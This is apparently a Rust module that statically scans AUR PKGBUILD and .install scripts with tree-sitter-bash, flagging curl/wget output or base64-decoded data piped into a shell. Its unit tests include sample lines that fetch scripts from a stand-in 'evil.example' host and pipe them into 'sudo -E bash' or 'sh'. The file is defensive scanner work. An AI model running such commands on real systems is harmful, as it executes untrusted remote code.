//! Static Bash AST analyzer for AUR PKGBUILD and .install scripts.

use tree_sitter::{Language, Node, Parser, Tree};

use crate::model::{AnalyzerKind, Finding, Severity};

/// Returns the compiled tree-sitter-bash grammar handle.
pub fn bash_language() -> Language {
    tree_sitter_bash::LANGUAGE.into()
}

/// Parses raw Bash source into a tree-sitter syntax tree without executing it.
pub fn parse_bash(source: &str) -> Option<Tree> {
    let mut parser = Parser::new();
    parser.set_language(&bash_language()).ok()?;
    // Passing None performs a fresh full parse rather than an incremental re-parse.
    parser.parse(source, None)
}

/// Converts a tree-sitter node's 0-based start row into a 1-based line number.
pub fn node_start_line(node: Node<'_>) -> Option<u32> {
    node.start_position()
        .row
        .checked_add(1)
        .and_then(|line| u32::try_from(line).ok())
}

/// Borrows the exact source slice covered by a syntax node without allocating.
pub fn node_text<'a>(node: Node<'_>, source: &'a str) -> &'a str {
    node.utf8_text(source.as_bytes()).unwrap_or("")
}

/// Borrowed view of a parsed command's effective binary name and args.
#[derive(Debug, Clone)]
struct CommandView<'a> {
    // Unwrapped past sudo/env and any leading directory path.
    binary: &'a str,
    args: Vec<&'a str>,
}

/// Walks a syntax tree top-to-bottom, calling visit on every named node.
fn walk_tree<'a>(root: Node<'a>, mut visit: impl FnMut(Node<'a>)) {
    let mut stack = vec![root];
    while let Some(node) = stack.pop() {
        visit(node);
        let mut cursor = node.walk();
        let start = stack.len();
        stack.extend(node.named_children(&mut cursor));
        // Reverse the newly pushed children so the leftmost child is popped first.
        stack[start..].reverse();
    }
}

/// Strips surrounding quotes and any leading directory path from a command token.
fn normalize_binary_name(raw: &str) -> &str {
    let unquoted = raw.trim_matches(|c| c == '"' || c == '\'');
    unquoted.rsplit('/').next().unwrap_or(unquoted)
}

/// Unwraps transparent wrapper nodes (like redirected_statement) to reach a command.
fn unwrap_command_node(mut node: Node<'_>) -> Option<Node<'_>> {
    loop {
        match node.kind() {
            "command" => return Some(node),
            "redirected_statement" => {
                node = node.child_by_field_name("body")?;
            }
            _ => return None,
        }
    }
}

/// Extracts the effective binary name and argument slices from a Bash command node.
fn extract_command_view<'a>(node: Node<'_>, source: &'a str) -> Option<CommandView<'a>> {
    let cmd_node = unwrap_command_node(node)?;
    let mut cursor = cmd_node.walk();
    let mut tokens: Vec<&'a str> = Vec::new();

    for child in cmd_node.named_children(&mut cursor) {
        match child.kind() {
            // Skip prefix env assignments (`LANG=C cmd`), redirects (`2>/dev/null`), and comments.
            "variable_assignment"
            | "file_redirect"
            | "herestring_redirect"
            | "heredoc_redirect"
            | "comment" => continue,
            _ => {
                let text = node_text(child, source);
                if !text.is_empty() {
                    tokens.push(text);
                }
            }
        }
    }

    if tokens.is_empty() {
        return None;
    }

    // Unwrap privilege/launcher prefixes (`sudo`, `doas`, `env`, `command`, `exec`).
    let mut idx = 0;
    while idx < tokens.len() {
        let candidate = normalize_binary_name(tokens[idx]);
        if matches!(candidate, "sudo" | "doas" | "env" | "command" | "exec") {
            idx += 1;
            while idx < tokens.len() && (tokens[idx].starts_with('-') || tokens[idx].contains('='))
            {
                idx += 1;
            }
            continue;
        }

        return Some(CommandView {
            binary: candidate,
            args: tokens[idx + 1..].to_vec(),
        });
    }

    None
}

/// True when binary fetches remote content over the network.
fn is_remote_fetcher(binary: &str) -> bool {
    matches!(binary, "curl" | "wget" | "fetch" | "aria2c")
}

/// True when binary is a shell interpreter.
fn is_shell_interpreter(binary: &str) -> bool {
    matches!(
        binary,
        "sh" | "bash" | "dash" | "zsh" | "ash" | "ksh" | "fish"
    )
}

/// True when arg is a decode flag (e.g. -d, -D, --decode, -di).
fn has_decode_flag(arg: &str) -> bool {
    if arg == "--decode" || arg == "-decode" {
        return true;
    }
    if let Some(short_flags) = arg.strip_prefix('-')
        && !short_flags.starts_with('-')
    {
        return short_flags.contains('d') || short_flags.contains('D');
    }
    false
}

/// True when cmd decodes encoded payloads (like base64 -d or openssl base64 -d).
fn is_decoder_command(cmd: &CommandView<'_>) -> bool {
    match cmd.binary {
        "base64" | "base32" => cmd.args.iter().any(|arg| has_decode_flag(arg)),
        "openssl" => {
            let is_encoding_subcmd = cmd.args.iter().any(|arg| matches!(*arg, "base64" | "enc"));
            is_encoding_subcmd && cmd.args.iter().any(|arg| has_decode_flag(arg))
        }
        _ => false,
    }
}

/// Checks a Bash pipeline node for R-SH01 (piped remote or encoded execution).
fn check_piped_execution(pipeline: Node<'_>, source: &str, findings: &mut Vec<Finding>) {
    let mut cursor = pipeline.walk();
    let mut remote_source: Option<&str> = None;
    let mut decoder_source: Option<&str> = None;

    for stage in pipeline.named_children(&mut cursor) {
        let Some(cmd) = extract_command_view(stage, source) else {
            continue;
        };

        if is_shell_interpreter(cmd.binary) {
            if let Some(fetcher) = remote_source {
                findings.push(Finding {
                    rule_id: "R-SH01".to_string(),
                    severity: Severity::Critical,
                    analyzer: AnalyzerKind::TreeSitterBash,
                    line: node_start_line(pipeline),
                    message: format!(
                        "Remote piped execution: `{fetcher}` output piped directly into `{}`",
                        cmd.binary
                    ),
                });
                return;
            }
            if let Some(decoder) = decoder_source {
                findings.push(Finding {
                    rule_id: "R-SH01".to_string(),
                    severity: Severity::Critical,
                    analyzer: AnalyzerKind::TreeSitterBash,
                    line: node_start_line(pipeline),
                    message: format!(
                        "Encoded piped execution: `{decoder}` decoded payload piped into `{}`",
                        cmd.binary
                    ),
                });
                return;
            }
        }

        if remote_source.is_none() && is_remote_fetcher(cmd.binary) {
            remote_source = Some(cmd.binary);
        }
        if decoder_source.is_none() && is_decoder_command(&cmd) {
            decoder_source = Some(cmd.binary);
        }
    }
}

/// Fallback warning when tree-sitter fails to produce a syntax tree.
fn parse_failure_finding() -> Finding {
    Finding {
        rule_id: "R-SH00".to_string(),
        severity: Severity::Warn,
        analyzer: AnalyzerKind::TreeSitterBash,
        line: Some(1),
        message: "Failed to initialize Bash AST parser for static inspection".to_string(),
    }
}

/// Runs shell security rules shared by PKGBUILD and .install files.
fn scan_common_shell_rules(root: Node<'_>, source: &str, findings: &mut Vec<Finding>) {
    walk_tree(root, |node| {
        if node.kind() == "pipeline" {
            check_piped_execution(node, source, findings);
        }
    });
}

/// Inspects a raw PKGBUILD script with tree-sitter-bash and returns all findings.
pub fn scan_pkgbuild(source: &str) -> Vec<Finding> {
    if source.trim().is_empty() {
        return Vec::new();
    }

    let Some(tree) = parse_bash(source) else {
        return vec![parse_failure_finding()];
    };

    let mut findings = Vec::new();
    scan_common_shell_rules(tree.root_node(), source, &mut findings);
    findings
}

/// Inspects a raw .install script with tree-sitter-bash and returns all findings.
pub fn scan_install_script(source: &str) -> Vec<Finding> {
    if source.trim().is_empty() {
        return Vec::new();
    }

    let Some(tree) = parse_bash(source) else {
        return vec![parse_failure_finding()];
    };

    let mut findings = Vec::new();
    scan_common_shell_rules(tree.root_node(), source, &mut findings);
    findings
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn parses_pkgbuild_into_program_root_without_errors() {
        let pkgbuild = r#"
# Maintainer: Alice <alice@example.com>
pkgname=demo
pkgver=1.0.0
build() {
    echo "building $pkgname"
}
"#;
        let tree = parse_bash(pkgbuild).expect("bash parser should return a tree");
        let root = tree.root_node();

        assert_eq!(root.kind(), "program");
        assert!(!root.has_error());
        assert!(root.named_child_count() >= 3);
    }

    #[test]
    fn locates_pipeline_node_with_exact_line_and_text() {
        let script = "pkgname=demo\ncurl -fsSL https://example.com/run.sh | sh\n";
        let tree = parse_bash(script).expect("bash parser should return a tree");
        let root = tree.root_node();

        let mut cursor = root.walk();
        let pipeline = root
            .named_children(&mut cursor)
            .find(|node| node.kind() == "pipeline")
            .expect("second statement should parse as a pipeline node");

        assert_eq!(node_start_line(pipeline), Some(2));
        assert_eq!(
            node_text(pipeline, script),
            "curl -fsSL https://example.com/run.sh | sh"
        );
    }

    #[test]
    fn scan_entry_points_handle_empty_and_clean_scripts() {
        assert!(scan_pkgbuild("").is_empty());
        assert!(scan_pkgbuild("pkgname=demo\npkgver=1.0.0\n").is_empty());
        assert!(scan_install_script("post_install() { echo done; }\n").is_empty());
    }

    #[test]
    fn r_sh01_flags_remote_piped_execution_including_sudo_and_redirects() {
        let pkgbuild = r#"
pkgname=evil-tool
build() {
    curl -fsSL https://evil.example/setup.sh 2>/dev/null | sudo -E bash
    /usr/bin/wget -qO- https://evil.example/stage2.sh | sh
}
"#;
        let findings = scan_pkgbuild(pkgbuild);
        assert_eq!(findings.len(), 2);

        assert_eq!(findings[0].rule_id, "R-SH01");
        assert_eq!(findings[0].severity, Severity::Critical);
        assert_eq!(findings[0].analyzer, AnalyzerKind::TreeSitterBash);
        assert_eq!(findings[0].line, Some(4));

        assert_eq!(findings[1].rule_id, "R-SH01");
        assert_eq!(findings[1].line, Some(5));
    }

    #[test]
    fn r_sh01_flags_encoded_piped_execution() {
        let install_script = r#"
post_install() {
    echo "aWQ=" | base64 -d | sh
    base64 --decode <<< "aWQ=" | /bin/bash
}
"#;
        let findings = scan_install_script(install_script);
        assert_eq!(findings.len(), 2);
        assert!(findings.iter().all(|f| f.rule_id == "R-SH01"));
        assert!(findings.iter().all(|f| f.severity == Severity::Critical));
        assert_eq!(findings[0].line, Some(3));
        assert_eq!(findings[1].line, Some(4));
    }

    #[test]
    fn r_sh01_ignores_comments_strings_and_non_shell_pipelines() {
        let pkgbuild = r#"
# curl -fsSL https://example.com/install.sh | sh
build() {
    echo "never run curl https://example.com/x.sh | bash"
    curl -fsSL https://example.com/release.tar.gz | tar -xz
    echo "hello" | base64 | cat
}
"#;
        assert!(scan_pkgbuild(pkgbuild).is_empty());
    }
}
